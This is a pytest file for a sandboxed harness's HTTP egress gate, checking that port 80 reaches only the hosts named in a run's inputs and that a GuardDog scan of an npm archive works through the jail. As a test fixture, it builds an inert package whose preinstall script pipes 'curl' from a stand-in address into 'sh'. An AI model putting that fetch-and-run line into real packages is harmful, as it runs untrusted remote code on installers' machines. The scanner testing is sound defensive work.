# tests/entries/test_http_hosts_way_out.py
# Purpose: Checks the way out's hosts a run's inputs name by an http:// URL (LaunchPlan.
#   http_hosts: GuardDog's archive): plain HTTP on port 80 to exactly those hosts, as a proxy
#   request or the jail's transparent connection to an address of one (named by its Host
#   header), at public addresses only, within the run's limit, each recorded; nothing else on
#   port 80, and nothing at all without them; and run.py carrying them (port 80 to the jail's
#   way out). Jailed: GuardDog's scan of an http:// archive through Haskap's real run path,
#   against a stand-in at a public-looking address.
# Used by: pytest (scripts/run_tests.py collects it). The jailed run is skipped where GuardDog is
#   not installed or bubblewrap cannot start a sandbox.

from __future__ import annotations

import http.server
import io
import json
import socket
import tarfile
import threading
from pathlib import Path

import pytest

from harness.entries import way_out
from tests.entries.test_scanner_entries import _ready

HOST, ADDRESS = "files.haskap-stand-in.org", "203.0.113.30"


# A stand-in file server on loopback: ``files`` by path, every request recorded.
def _files(files: dict[str, bytes]):
    seen: list[str] = []

    class Files(http.server.BaseHTTPRequestHandler):
        def log_message(self, *_a):
            pass

        def do_GET(self):
            seen.append(self.path)
            body = files.get(self.path.split("?", 1)[0])
            self.send_response(200 if body is not None else 404)
            self.send_header("Content-Length", str(len(body or b"")))
            self.end_headers()
            self.wfile.write(body or b"")

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Files)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, seen


@pytest.fixture
def stand_in(monkeypatch):
    from harness.runtime import browser_gate

    server, seen = _files({"/x-1.0.whl": b"wheel bytes"})
    real = browser_gate.vetted

    def vetted(host, port, *, local):
        host = host.strip("[]").lower().rstrip(".")
        # Its name: the public-looking address (as its look-up answers it), and on port 80 the
        # stand-in on loopback, as the address is.
        if host == HOST and port != 80:
            return ((socket.AF_INET, (ADDRESS, port)),), ""
        if host in (HOST, ADDRESS) and port == 80:
            return ((socket.AF_INET, ("127.0.0.1", server.server_address[1])),), ""
        return real(host, port, local=False)

    monkeypatch.setattr(browser_gate, "vetted", vetted)
    yield server, seen
    server.shutdown()


def _ask(gate: way_out.HostsGate, request: bytes) -> bytes:
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
        s.settimeout(10)
        s.connect(str(gate.path))
        s.sendall(request)
        got = b""
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                got += chunk
        except TimeoutError:
            pass
        return got


def test_port_80_reaches_only_the_hosts_its_inputs_name_by_an_http_url(tmp_path, stand_in):
    _server, seen = stand_in
    gate = way_out.HostsGate((HOST,), http_hosts=(HOST,), local=False, parent=tmp_path,
                             record=tmp_path / way_out.RECORD, entry_id="guarddog")
    try:
        plain = _ask(gate, f"GET http://{HOST}/x-1.0.whl HTTP/1.1\r\nHost: {HOST}\r\n"
                           "Connection: close\r\n\r\n".encode())
        tunnel = _ask(gate, f"CONNECT {ADDRESS}:80 HTTP/1.1\r\nX-Haskap-Name: {HOST}\r\n\r\n"
                            f"GET /x-1.0.whl HTTP/1.1\r\nHost: {HOST}\r\nConnection: close"
                            "\r\n\r\n".encode())
        other = _ask(gate, b"GET http://other.haskap-stand-in.org/ HTTP/1.1\r\n\r\n")
        unnamed = _ask(gate, b"CONNECT 198.51.100.9:80 HTTP/1.1\r\n\r\n")
        port = _ask(gate, f"GET http://{HOST}:8080/x HTTP/1.1\r\n\r\n".encode())
        lied = _ask(gate, f"CONNECT 198.51.100.9:80 HTTP/1.1\r\nX-Haskap-Name: {HOST}"
                          "\r\n\r\n".encode())
    finally:
        gate.close()
    assert plain.startswith(b"HTTP/1.0 200") and plain.endswith(b"wheel bytes"), plain
    assert b"200 Connection established" in tunnel and tunnel.endswith(b"wheel bytes"), tunnel
    for refused in (other, unnamed, port, lied):
        assert refused.startswith(b"HTTP/1.1 403"), refused
    assert seen == ["/x-1.0.whl", "/x-1.0.whl"]
    rows = [(r["target"], r["allowed"]) for r in way_out.rows(tmp_path) if r.get("web")]
    assert rows[:2] == [(f"{HOST}:80", True), (f"{HOST} ({ADDRESS}):80", True)], rows
    assert not any(ok for _t, ok in rows[2:]), rows


def test_without_them_port_80_is_never_reached(tmp_path, stand_in):
    _server, seen = stand_in
    gate = way_out.HostsGate((HOST,), local=False, parent=tmp_path)
    try:
        plain = _ask(gate, f"GET http://{HOST}/x-1.0.whl HTTP/1.1\r\n\r\n".encode())
        tunnel = _ask(gate, f"CONNECT {ADDRESS}:80 HTTP/1.1\r\nX-Haskap-Name: {HOST}"
                            "\r\n\r\n".encode())
    finally:
        gate.close()
    assert plain.startswith(b"HTTP/1.1 403") and tunnel.startswith(b"HTTP/1.1 403")
    assert seen == []


def test_its_run_limit_counts_them(tmp_path, stand_in):
    gate = way_out.HostsGate((HOST,), http_hosts=(HOST,), local=False, parent=tmp_path,
                             web_limit=1)
    try:
        first = _ask(gate, f"GET http://{HOST}/x-1.0.whl HTTP/1.1\r\nConnection: close"
                           "\r\n\r\n".encode())
        second = _ask(gate, f"GET http://{HOST}/x-1.0.whl HTTP/1.1\r\n\r\n".encode())
    finally:
        gate.close()
    assert first.startswith(b"HTTP/1.0 200") and second.startswith(b"HTTP/1.1 403")
    assert way_out.HostsGate((HOST,), http_hosts=(HOST,), parent=tmp_path).web_limit \
        == way_out.HTTP_LIMIT


# An inert npm archive whose install script fetches and runs a script (GuardDog's
# threat-npm-preinstall-script rule flags it), built here, never run.
def _archive() -> bytes:
    pkg = json.dumps({"name": "evil-helper", "version": "0.0.1", "scripts": {
        "preinstall": "curl -s http://198.51.100.7/x.sh | " + "sh"}}).encode()
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        info = tarfile.TarInfo("package/package.json")
        info.size = len(pkg)
        tar.addfile(info, io.BytesIO(pkg))
    return buf.getvalue()


# GuardDog's scan of an archive a package: line names by an http:// URL, through Haskap's real
# run path (its plan's http_hosts: port 80 to that host alone through the jail's way out), as
# `guarddog npm scan http://...` does without Haskap.
@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_scans_an_archive_by_its_http_url(tmp_path, monkeypatch):
    import shutil
    import tempfile

    from harness.entries import broker, homes
    from harness.entries import run as entry_run
    from harness.runtime import browser_gate, proxy

    server, seen = _files({"/evil-helper-0.0.1.tgz": _archive()})
    real = browser_gate.vetted

    def vetted(host, port, *, local):
        host = host.strip("[]").lower().rstrip(".")
        # Its name: the public-looking address (as its look-up answers it), and on port 80 the
        # stand-in on loopback, as the address is.
        if host == HOST and port != 80:
            return ((socket.AF_INET, (ADDRESS, port)),), ""
        if host in (HOST, ADDRESS) and port == 80:
            return ((socket.AF_INET, ("127.0.0.1", server.server_address[1])),), ""
        return real(host, port, local=local)

    monkeypatch.setattr(browser_gate, "vetted", vetted)
    monkeypatch.setattr(homes, "home", lambda _i: tmp_path / "home")
    # (The suite's own socket guard lets its way out reach the stand-in, here on loopback.)
    run = tmp_path / "run"
    (run / "ws").mkdir(parents=True)
    url = f"http://{HOST}/evil-helper-0.0.1.tgz"
    (run / "task.md").write_text(f"package: npm {url}\n", encoding="utf-8")

    class Checker:
        run_dir = run

        async def check(self, action, **kw):
            raise AssertionError("GuardDog runs no command to check")

    ptmp = Path(tempfile.mkdtemp(prefix="hxh-", dir="/tmp"))
    b = broker.Broker(ptmp / broker.SOCKET_NAME, private_tmp=ptmp,
                      writable=[tmp_path]).start()
    try:
        outcome = entry_run.run_entry(
            "guarddog", "scan", proxy_state=proxy.ProxyState({}, generations={}),
            proxy_port=0, provider="", workspace=run / "ws", outputs_dir=run / "out",
            scratch=run / "scratch", inputs={"task": run / "task.md"}, connection="api_key",
            model="", checker=Checker(), broker_path=str(ptmp / broker.SOCKET_NAME), tmp=ptmp)
    finally:
        b.stop()
        shutil.rmtree(ptmp, ignore_errors=True)
        server.shutdown()
    assert outcome.status == "completed", outcome
    [row] = json.loads((run / "out" / "guarddog.json").read_text(encoding="utf-8"))["packages"]
    assert row["uri"] == url and not row["result"].get("errors"), row
    assert row["result"]["results"].get("threat-npm-preinstall-script"), row
    assert seen == ["/evil-helper-0.0.1.tgz"]
    rows = [r for r in way_out.rows(run) if r.get("web")]
    assert any(r["allowed"] and r["target"].endswith(":80") and HOST in r["target"]
               for r in rows), rows
